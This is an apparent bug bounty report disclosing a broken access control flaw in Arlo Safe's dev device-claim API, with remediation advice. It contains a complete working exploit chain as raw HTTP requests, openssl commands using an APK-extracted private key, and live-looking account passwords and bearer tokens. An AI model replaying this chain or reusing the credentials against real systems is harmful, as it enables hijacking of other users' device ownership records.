# [P1] Broken Access Control / BOLA: any self-registered account can claim another account's Arlo Safe device through the unvalidated claim API (verifydeviceclaim / claimdevice, myapigoldendev.arlo.com)

## Description

Insecure Direct Object Reference (IDOR) occurs when there are no access control checks to verify if a request to interact with a resource is valid. An IDOR vulnerability within this application allows an attacker to view/modify Personally Identifiable Information (PII) by iterating through object identifiers.

On `https://myapigoldendev.arlo.com` (goldendev), device ownership is established by a two-endpoint claim chain that never validates the object it operates on. `POST /arlosafe/user/{userId}/device/verifydeviceclaim` mints a claimCode from the attacker-controlled `deviceId` serial with no serial-registry or ownership check (a completely fabricated serial is minted 1/1), and `POST /arlosafe/user/{userId}/device/claimdevice` attaches that serial to the caller without resolving its current owner, so the same serial ends up registered to two unrelated accounts at once. The only device proof both endpoints trust is an RSA-2048 signature made with a private key shipped in the public Arlo Safe 1.3.8 APK (`assets/keys/0b309a83f3b846218b8c81f439e9b33a.pvt`); the signature covers the serial alone, not the requesting account, so the identical signature string mints codes for any account. Controls on adjacent paths prove only the ownership check is missing: the same gateway rejects a cross-account device-list read with 4303, and the claim path rejects a second device with 4003 ("Your account can pair only with one Arlo Safe device") - the server counts devices per account but never checks whose device it is counting. Two stacked authorization failures on the same API (mint: no registry, no ownership; attach: no ownership) give every self-registered account a complete claim primitive over every serial.

Preconditions (setup, not the defect): a self-registered goldendev account (open registration, no email verification), its phone smart-device uuid registered once through the app's own login step (`POST /arlosafe/users/{userId}/smartdevices/{uuid}`, otherwise verifydeviceclaim returns 4005), the APK-shipped private key, extractable by anyone with `unzip`, and the target serial, which the attacker must already know (printed on the device and its packaging, visible in the owner's app, or leaked elsewhere - the API offers no serial enumeration). All accounts below are owned by the reporter and all requests were sent through Burp Suite. Steps 1-2 below cover this one-time setup.

## Business Impact

IDOR can lead to reputational damage for the business through the impact to customers' trust. The severity of the impact to the business is dependent on the sensitivity of the data being stored in, and transmitted by the application.

As an attacker, I could, and did with a single account pair I own:

- Mint a claim code for a device serial already bound to another account, with zero relationship to that account, that device, or any hardware: 1/1 request accepted with no ownership or already-claimed rejection (step 5). The claimCode challenge even decrypts with the same shipped key to `ADR128XZ4177Q,4c1588e3-7653-41b3-b907-8aca4a5a4875` (the victim's serial plus a server nonce), because the server encrypts its challenge to the "device" key that sits inside the public APK.
- Attach the victim's device serial to my own account with a single `claimdevice` call (step 6): my authenticated device list then shows the victim's serial, and read-backs from both tokens show the same serial simultaneously registered to two unrelated accounts (step 7). The registry's core invariant, one device serial maps to one owning account, is broken, and the attacker's binding is a co-equal ownership record: it appears in the attacker's own device list and is fully under the attacker's control (removed at will by the attacker's DELETE in cleanup, with no error ever surfaced to the victim, whose own reads kept returning 200 with the entry intact).
- Claim serials that do not exist at all: with my account back to zero devices after cleanup, a completely fabricated serial was minted 1/1 (step 10), proving the server keeps no serial registry, so any serial string, including serials of real devices disclosed anywhere, is claimable by any free account.
- Observe the contrast that pinpoints the defect: the server rejects my cross-account read of the victim's device list (4303) and rejects a second device on my account (4003), so both the token-binding check and a pairing quota exist on adjacent paths - only the claim chain lacks the ownership validation (steps 4 and 8).

Honest bounds, measured and stated: the victim in this PoC is a reporter-owned account whose device binding was created through the app's own standard flow; the stolen record is the arlosafe registry binding only (the attached entry contains nothing but attacker-supplied fields - no hmsweb camera data or control is transferred); and production `myapi.arlo.com` rejects the same forged signature with error 4301, so the confirmed exposure is the goldendev environment. Within those bounds the primitive is total: every device serial in the registry, real or invented, can be bound to any self-registered account, ownership records can be mass-falsified one device per free account, and operations must manually audit and unwind fraudulent bindings. Because the two endpoints of the same claim API fail in complementary ways (mint: no serial registry and no ownership check; attach: no ownership check), the chain grants a complete device-claim takeover primitive, which I assess as P1.

## Steps to Reproduce

1. **Setup, two accounts owned by the reporter, both self-registered on goldendev (open registration, no email verification). Each account mints its own token (TOKEN_A / TOKEN_V below, used with `Auth-Version: 2` in every request of that account):**

**User Account A (attacker)** `dangphongf8574d@bugcrowdninja.com` / `Arl0!B8574#atk1` (base64 `QXJsMCFCODU3NCNhdGsx`), userId `DEV-342-221782069`, owns no devices:

```http
POST /ocapi/accounts/v1/auth HTTP/1.1
Host: myapigdev-web.arlo.com
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0

{"email": "dangphongf8574d@bugcrowdninja.com", "password": "QXJsMCFCODU3NCNhdGsx", "language": "en", "EnvSource": "goldendev"}
```

```json
{"meta":{"code":200},"data":{"_type":"AccessTokenV2","token":"2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR","userId":"DEV-342-221782069","authenticated":1795772799,"issued":1795772799,"expiresIn":1811552799,"mfa":false,"authCompleted":true,"type":"USER","MFA_State":"ENABLED"}}
```

**User Account V (victim)** `dangphongf8574d+1@bugcrowdninja.com` / `Arl0!B8574#vic1` (base64 `QXJsMCFCODU3NCN2aWMx`), userId `DEV-342-221781099`, owns no devices at the start:

```http
POST /ocapi/accounts/v1/auth HTTP/1.1
Host: myapigdev-web.arlo.com
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0

{"email": "dangphongf8574d+1@bugcrowdninja.com", "password": "QXJsMCFCODU3NCN2aWMx", "language": "en", "EnvSource": "goldendev"}
```

```json
{"meta":{"code":200},"data":{"_type":"AccessTokenV2","token":"2_of0n3e_vWxKgtU60v1epeWkIKhkhGtXo5MWmkDfVnW7t502_L5bw0DAwcdbOjIAaT1NpD5h34xzvRNQNuGnneuOnhzPxknLukvk6DeSVNZIlXCEH1mt3jwY17hi8djXFjay9zavVujSKY9BkvVmDWAE0Ru3fVBO6TCfGOWTOyt6SK0GkDogu02XqmHYjWEV_II70IbjG-zWJ9SVLJkFqOxEYmMCwT4rfFuk0o7SQSfu6f_kHpfLDKu39zDFg2L95AKCEfEftwxrlet8tFmNMBZ3mwJsHcn5UFfM1SI4IeM2cTGSgzHb8tbURW5ea90semU2jCiKG2ZxwMdRfLPGC0o1","userId":"DEV-342-221781099","authenticated":1795772802,"issued":1795772802,"expiresIn":1811552802,"mfa":false,"authCompleted":true,"type":"USER","MFA_State":"ENABLED"}}
```

2. One-time setup per account - each account registers its phone smart-device through the app's own login step (`POST /arlosafe/users/{userId}/smartdevices/{uuid}` with a standard device-info body; without it verifydeviceclaim returns 4005), then fetches its own device list to record the empty baseline:

```
# User Account A (attacker, TOKEN_A)
POST /arlosafe/users/DEV-342-221782069/smartdevices/7f3e9a1c5b2d4806   -> 200 {"success":true}
GET  /arlosafe/user/DEV-342-221782069/devices   (TOKEN_A)   -> 200 {"data":{"userDeviceSafeList":[]},"success":true}
# User Account V (victim, TOKEN_V)
POST /arlosafe/users/DEV-342-221781099/smartdevices/c9e2f4a6081b3d75   -> 200 {"success":true}
GET  /arlosafe/user/DEV-342-221781099/devices   (TOKEN_V)   -> 200 {"data":{"userDeviceSafeList":[]},"success":true}
```

3. Give the victim a device through the app's own standard claim flow (this is normal product usage, not the defect): sign the serial `ADR128XZ4177Q` with the APK-shipped key, verify, decrypt the challenge, sign the nonce, claim:

```
POST /arlosafe/user/DEV-342-221781099/device/verifydeviceclaim  {"deviceId":"ADR128XZ4177Q","uuid":"c9e2f4a6081b3d75","birthDocumentId":"0b309a83f3b846218b8c81f439e9b33a","signature":"czLc5Xiu..."}   -> 200 {"claimCode":"bXBmZViP..."}
POST /arlosafe/user/DEV-342-221781099/device/claimdevice       {"deviceId":"ADR128XZ4177Q",...,"claimCode":"H3Ka9AFi..."}                                                            -> 200 (device in V's userDeviceSafeList)
GET  /arlosafe/user/DEV-342-221781099/devices                    (TOKEN_V)                                                                                                            -> 200 (see below)
```

```json
{"data":{"userDeviceSafeList":[{"deviceName":"Arlo Safe Button","deviceType":"BLE","modelId":"ADR128X","deviceId":"ADR128XZ4177Q","deviceProperties":{"currentFwVersion":"1.0.0","batteryLevel":100,"macAddress":null},"connectedClients":[{"uuid":"c9e2f4a6081b3d75","clientName":"Android Device","userAgent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0"}]}]},"success":true}
```

{{screenshot}}

4. Control 1 (reads do enforce the token-to-user binding) - as **User Account A**, read the victim's device list with A's token on the victim's path. The gateway rejects it:

```http
GET /arlosafe/user/DEV-342-221781099/devices HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: 2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0
```

```json
{"data":{"error":"4303","message":"User doesn't have access to this resource","reason":"User doesn't have access to this resource."},"success":false}
```

{{screenshot}}

5. EXPLOIT (mint, cross-account) - as **User Account A** (attacker), request a claim code for the serial the victim owns. A has zero relationship to V and has never touched the device; every input comes from A itself: A's token, A's own registered phone uuid, and a signature over the serial computed with the private key shipped inside the public APK (`openssl dgst -sha256 -sign 0b309a83f3b846218b8c81f439e9b33a.pvt`). Nothing is taken from the victim: SHA256withRSA is deterministic, and the signature covers only the serial, so A's signature is byte-identical to the victim's signature from step 3 - the "device proof" binds to no account. The server mints the code with no ownership or already-claimed rejection:

```http
POST /arlosafe/user/DEV-342-221782069/device/verifydeviceclaim HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: 2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0

{"deviceId": "ADR128XZ4177Q", "uuid": "7f3e9a1c5b2d4806", "birthDocumentId": "0b309a83f3b846218b8c81f439e9b33a", "signature": "czLc5XiuMtOZdj1Km0wWCnAphiGOEzMW2TNG7uZOp6uO60RCwdLQsIFe2XY9RiOG7R4UljDeR66c2nVnOjISYNRUoaDVVpRtNz2hCZCLTZbZ8fhqb1x3EmUQWLzOYKY0nl11gjqcV8c8z/MbNJHWVeEoQPHGnEGx/bGboMQy6P0OmTkKEJx0QD4npH8YK+DNYN43rUWeqZx0tUTbli5xSCVR+wSbRBOeh4Y6eqTxb/ohyjsIilNGsuuoUtFRxr57TdW54G5Uq7msDzypigq0OsY2cBc0XyUaFHqtyCbY3AGcfKtZ+zd2vHapE2dFIFYVAwQlzprcRvJqk8eI25giUQ=="}
```

```json
{"data":{"deviceId":"ADR128XZ4177Q","claimCode":"k1kfXTs24B0f41yjNvrNqiVcPJ/jaokagZLeqmQeBWvB3AQiwDeO3w3wFNOJjWK76ZtpFjUIsgePsqhf61w0aId4AnqEwwsPLPCpgB+CA6HFNc3NCCcBWifoposudPaowcNSKFp05EEgoYkqoa18Wb/fY3bwsMNCX6M+e4+NLMDJJnEnz/koZLUyAgX+shRGIR43Rz1ZReQ60xtAkA8XuWaD7xE5HH/G0ZVPtpOcW4Ohfy/inMKE4vlgTmkODzOWLVuuN90AbqiyDVj5O8SOal3H9EAZpbfQuUhyQSkuDCGlGX74wqzd0ZZ5M6y9iy0ux/Cb9SatDQFLfGmnOsvpFQ=="},"success":true}
```

The claimCode decrypts with the same shipped key (`openssl pkeyutl -decrypt -inkey 0b309a83f3b846218b8c81f439e9b33a.pvt`) to `ADR128XZ4177Q,4c1588e3-7653-41b3-b907-8aca4a5a4875`; the nonce after the comma is then signed with the same key and becomes the `claimCode` of the attach request below.

{{screenshot}}

6. EXPLOIT (attach, the decisive write) - as **User Account A**, attach the victim's serial to A's account:

```http
POST /arlosafe/user/DEV-342-221782069/device/claimdevice HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: 2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0

{"deviceName": "Arlo Safe Button", "deviceType": "BLE", "modelId": "ADR128X", "deviceProperties": {"currentFwVersion": "1.0.0", "batteryLevel": 100}, "deviceId": "ADR128XZ4177Q", "connectedClient": {"uuid": "7f3e9a1c5b2d4806", "clientName": "Android Device"}, "birthDocumentId": "0b309a83f3b846218b8c81f439e9b33a", "claimCode": "W9cxKxGGzp901POXXMgszaL5nrXCK2qhAavuw6+Dmf68p31vOmy+pmOhlV4VzPcjlHFJmvlnFQjSyHFvIzhroG60W2F27KGl0tWzKbKEHNW8XkdJcLmZGvTPpuY8Liw1+xt96Y3sCARSn0BpbBie46QDZ59vJJ6/E0N8WASRtlEFTYWbaKzf4Pz6hg+BzJZeik7DC7s1gjtNmvbAvIkrNIOEA3ByPa5CcdhcfHQ76+ZC87Tt+D2bvWMdVkARLUJBivUVj89a47udIg3ktv2XpRJbQ8BgpWlPjFYrUMsI/wevfgjMH6TqsvQBEhXeIMHNcPQPONmDdnp42usArMyx6g=="}
```

```json
{"data":{"userDeviceSafeList":[{"deviceName":"Arlo Safe Button","deviceType":"BLE","modelId":"ADR128X","deviceId":"ADR128XZ4177Q","deviceProperties":{"currentFwVersion":"1.0.0","batteryLevel":100,"macAddress":null},"connectedClients":[{"uuid":"7f3e9a1c5b2d4806","clientName":"Android Device","userAgent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0"}]}]},"success":true}
```

{{screenshot}}

7. IMPACT - read the device list of **both** accounts with their own tokens. The same serial is now registered to both, while the victim was never notified and nothing failed on the victim side:

```http
GET /arlosafe/user/DEV-342-221782069/devices HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: 2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0
```

```json
{"data":{"userDeviceSafeList":[{"deviceName":"Arlo Safe Button","deviceType":"BLE","modelId":"ADR128X","deviceId":"ADR128XZ4177Q","deviceProperties":{"currentFwVersion":"1.0.0","batteryLevel":100,"macAddress":null},"connectedClients":[{"uuid":"7f3e9a1c5b2d4806","clientName":"Android Device","userAgent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0"}]}]},"success":true}
```

The victim's own token returns the same serial with the victim's client uuid (entry unchanged from step 3):

```json
{"data":{"userDeviceSafeList":[{"deviceName":"Arlo Safe Button","deviceType":"BLE","modelId":"ADR128X","deviceId":"ADR128XZ4177Q","deviceProperties":{"currentFwVersion":"1.0.0","batteryLevel":100,"macAddress":null},"connectedClients":[{"uuid":"c9e2f4a6081b3d75","clientName":"Android Device","userAgent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0"}]}]},"success":true}
```

{{screenshot}}

8. Control 2 (the claim path has validation, but only a quantity quota, never ownership) - as **User Account A**, request a claim code for a second serial while already holding the victim's device. The server rejects the quantity, proving the claim path can reject requests and simply never checks whose serial it is attaching:

```http
POST /arlosafe/user/DEV-342-221782069/device/verifydeviceclaim HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: 2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0

{"deviceId": "ADR128XQ0Z9Z9", "uuid": "7f3e9a1c5b2d4806", "birthDocumentId": "0b309a83f3b846218b8c81f439e9b33a", "signature": "QZ+SdB7/AkkSsEWwokRO5w+/qf3lnYnDA3Vz0eRCmV2fQueLU1zrvuNB7CpyEz0S4+zbdnBm4xe1MVt9iz2DKMBxmGuHPB8lInJDM/wmo2fY6W0cx/7r2n53Xqb1sZsisz0zw6IF2tmi9M1a7KiSYiuzc1OaJdGzEm54YYuls41KwuGtdA1aZCWV+9FmXVwt0yXWUFfyEKQrXyhtqId0d+rYjZqWzI4BzOzRjirSwiNFcsNJbSkJxhWxduqDWwoofwE0qAjXn25wLkdpQi0JQBMtOG79aMfod/vaPJdJbsASHHnfnpToUAlolaFxyyDTHY9zJwEZn+bkp7BpaKmzSw=="}
```

```json
{"data":{"error":"4003","message":"Your account can pair only with one Arlo Safe device. Please remove the paired device from your account before pairing it with a new Arlo Safe device.","reason":"There is already a device which is claimed."},"success":false}
```

{{screenshot}}

9. Cleanup performed by the reporter: `DELETE /arlosafe/user/DEV-342-221782069/device/ADR128XZ4177Q` (TOKEN_A) `-> 200 {"success":true}` and `DELETE /arlosafe/user/DEV-342-221781099/device/ADR128XZ4177Q` (TOKEN_V) `-> 200 {"success":true}`; both accounts' device lists read back empty, matching the pre-test baseline. No production write was performed at any point.

10. No serial registry - as **User Account A**, back to zero devices after cleanup, request a claim code for the completely fabricated serial `ADR128XQ0Z9Z9`. The server mints it 1/1, so any serial string is claimable:

```http
POST /arlosafe/user/DEV-342-221782069/device/verifydeviceclaim HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: 2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0

{"deviceId": "ADR128XQ0Z9Z9", "uuid": "7f3e9a1c5b2d4806", "birthDocumentId": "0b309a83f3b846218b8c81f439e9b33a", "signature": "QZ+SdB7/AkkSsEWwokRO5w+/qf3lnYnDA3Vz0eRCmV2fQueLU1zrvuNB7CpyEz0S4+zbdnBm4xe1MVt9iz2DKMBxmGuHPB8lInJDM/wmo2fY6W0cx/7r2n53Xqb1sZsisz0zw6IF2tmi9M1a7KiSYiuzc1OaJdGzEm54YYuls41KwuGtdA1aZCWV+9FmXVwt0yXWUFfyEKQrXyhtqId0d+rYjZqWzI4BzOzRjirSwiNFcsNJbSkJxhWxduqDWwoofwE0qAjXn25wLkdpQi0JQBMtOG79aMfod/vaPJdJbsASHHnfnpToUAlolaFxyyDTHY9zJwEZn+bkp7BpaKmzSw=="}
```

```json
{"data":{"deviceId":"ADR128XQ0Z9Z9","claimCode":"YpK90KJKg5fz8Zk4pKt6z5cFR0yZtEZ1DYlIVe9o0/q00z3+VGj4inwRTPsJyKd+uXd24Mx+/Z7Ihcp57UIfU8L3A2ig1xulicKfo1oP8u5wxTmhRuAh5TvMHms/naty90gWZgsZNiMO1U7BwExVyQAaE3lzngQ0LeLWB4kuXkjqqGpZI/+lKTPL8CPolMBuT5s4iCDhyZYtuzxP4qFVuafD3nxYQOuGtv3PW+66QaBtDKyovLx0kxoOu9AgKy+c2NRauPJ8Ar8JQyvYlPuG77pwtfjKUajJ0MTKspnMhBJCS/3otjpnculaIy7XyKuEsNZ/l84QhCmWlaQ6x8AxTw=="},"success":true}
```

{{screenshot}}

## Proof of Concept (PoC)

A malicious attacker could leverage this BOLA to attach another account's device serial to their own account: the `deviceId` serial is the object reference, fully attacker-controlled, and the server writes a device-ownership record into the attacker's `userDeviceSafeList` using only the attacker's token, without resolving the serial's existing owner:

``` bash
POST /arlosafe/user/DEV-342-221782069/device/claimdevice HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: 2_oOU6iib0mQZWz6VhqNQtGALjhVxfrIgll2pGmsDemVApsxUUJ1w96GunfW0Z_lrkaLa0mPtHbaKSyvOuFukzBrxiacad6KCOe8fwO80M0bHfJtJIHaYEcl_AoGU9ffwwNHo-IFNz5TzYvQYxrVkYwsbHey6nhdWzBy9jUGsiXjQk3vEb0o6fiEGnuenxuAQFLzgBy_CglXxFfP56F6dDi73J-3HcvdoUlWDYe0v11oBxnpL6DN68zrkoD_X_P1imaBEz35WUy6NrUxsQYwjzwUZAw9pffHXzC91J2o2GsNi6-LF7YHH6txt5uOcJoXymNZRwX4X6XRBUAgRgQExOTR
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0

{"deviceName": "Arlo Safe Button", "deviceType": "BLE", "modelId": "ADR128X", "deviceProperties": {"currentFwVersion": "1.0.0", "batteryLevel": 100}, "deviceId": "ADR128XZ4177Q", "connectedClient": {"uuid": "7f3e9a1c5b2d4806", "clientName": "Android Device"}, "birthDocumentId": "0b309a83f3b846218b8c81f439e9b33a", "claimCode": "W9cxKxGGzp901POXXMgszaL5nrXCK2qhAavuw6+Dmf68p31vOmy+pmOhlV4VzPcjlHFJmvlnFQjSyHFvIzhroG60W2F27KGl0tWzKbKEHNW8XkdJcLmZGvTPpuY8Liw1+xt96Y3sCARSn0BpbBie46QDZ59vJJ6/E0N8WASRtlEFTYWbaKzf4Pz6hg+BzJZeik7DC7s1gjtNmvbAvIkrNIOEA3ByPa5CcdhcfHQ76+ZC87Tt+D2bvWMdVkARLUJBivUVj89a47udIg3ktv2XpRJbQ8BgpWlPjFYrUMsI/wevfgjMH6TqsvQBEhXeIMHNcPQPONmDdnp42usArMyx6g=="}
```

The server accepts the attach with the attacker's token and returns the stolen serial inside the attacker's own device list:

``` http
HTTP/1.1 200

{"data":{"userDeviceSafeList":[{"deviceName":"Arlo Safe Button","deviceType":"BLE","modelId":"ADR128X","deviceId":"ADR128XZ4177Q","deviceProperties":{"currentFwVersion":"1.0.0","batteryLevel":100,"macAddress":null},"connectedClients":[{"uuid":"7f3e9a1c5b2d4806","clientName":"Android Device","userAgent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0"}]}]},"success":true}
```

Below is a screenshot demonstrating the exposed object executing (the attacker-token claimdevice and its 200 response):

{{screenshot}}

The victim's own authenticated read still returns the same serial with the victim's client uuid, so both accounts now hold a binding of one device serial, proof that the attacker's request really created a co-equal ownership record over the victim's device:

``` http
GET /arlosafe/user/DEV-342-221781099/devices HTTP/1.1
Host: myapigoldendev.arlo.com
Auth-Version: 2
Authorization: <User Account V (victim) AccessTokenV2>

HTTP/1.1 200

{"data":{"userDeviceSafeList":[{"deviceName":"Arlo Safe Button","deviceType":"BLE","modelId":"ADR128X","deviceId":"ADR128XZ4177Q","deviceProperties":{"currentFwVersion":"1.0.0","batteryLevel":100,"macAddress":null},"connectedClients":[{"uuid":"c9e2f4a6081b3d75","clientName":"Android Device","userAgent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:156.0) Gecko/20100101 Firefox/156.0"}]}]},"success":true}
```

The following screenshot(s) demonstrate(s) this additional impact:

{{screenshot}}

- The victim's device serial is simultaneously bound to two unrelated accounts: the registry's one-serial-one-owner invariant is broken, the attacker's binding is visible in the attacker's account and removable by the attacker at will, and no error is surfaced to the victim (the victim's reads keep returning 200 with the entry intact).
- The mint leg accepted the same serial and, on an empty account, a completely fabricated serial (no server-side serial registry), so the primitive covers every serial, not only this test device.

## Remediation

- Add an ownership check at both endpoints before any state change: reject with a structured "device already claimed" error when the serial is bound to another account (the 4003 quota path shows where this check belongs).
- Validate serials server-side against the `birthDocumentId` registry and reject unknown serials (the fabricated serial `ADR128XQ0Z9Z9` was accepted 1/1).
- Remove the shipped private key from public APK assets, rotate the exposed birth-document keys, and bind the signature to the requesting account so it is not replayable across accounts.
- Port production's validation to the dev environments (myapi.arlo.com rejects the same forged signature with 4301) and add negative regression tests: account A's token plus a serial owned by B must be rejected at both endpoints.
